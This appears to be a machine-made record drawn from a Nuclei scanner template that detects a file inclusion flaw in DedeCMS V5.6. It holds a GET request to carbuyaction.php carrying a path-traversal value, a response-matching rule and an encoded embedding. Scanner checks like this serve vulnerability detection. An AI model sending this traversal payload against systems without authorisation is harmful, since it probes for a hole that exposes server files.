# Slot: a9b72e0b3a2efad5
## Domain
security/nuclei/high

## Invariant
DedeCmsV5.6 Carbuyaction Fileinclude

## Context
tags: dedecms, vuln
cwe: CWE-23, CWE-73
provenance: nuclei-templates/http/vulnerabilities/dedecms/dedecms-carbuyaction-fileinclude.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/plus/carbuyaction.php?dopost=return&code=../../']

## Gate
- word part=body values=['Cod::respond()'] cond=and
- status part=body values=[200] cond=or

## Embedding
5fH79CPvAAPv9w/xAAgD/f8OCfkE/ALx9xAFAv3MAPT9/QLt/Qb9CwIL8wAEAwcKCwAT9vMG/vsYAPUYDAbSAg0PAvj5CPv88jYB/vj89fzuBPf8+AYDDgb//PESBOv8FOwHf+f79wEE/OfwDwwK9xLWBeIHBun+DfgSBhT+/xUJB/AMAv0QBwz3+vX2/QDz/AvfBf4C9Cr2AgMUCQL3BgjwACwD8+8ICvfsAAbz+vkFCQEQ7gb7HvwD3gMQCv/6Avn88vj4B+kxFPYL8PH37Af27v4D/OoFBxATAPj+74n65/P19wn8/vkTE+/eCfYQ9voUBvXxCPgELAgN/gcUAusBAucVCAMADvnpE+YD/w4D/hvwF/8I8AAODAoAAfoF+ff0FwYIGvfqEgb6++r3CfoZ/gkT9f8S+wLy7/YcA6kCFQ33/xbx5O74DPfw/xkL/gsO7/8wCvcM7RcOBfQICAoBBAgEDQnzEfr/AfEK/BMKBQn1+BQECfL7+wYFBgf1

## Metadata
- source: marked
- severity: high
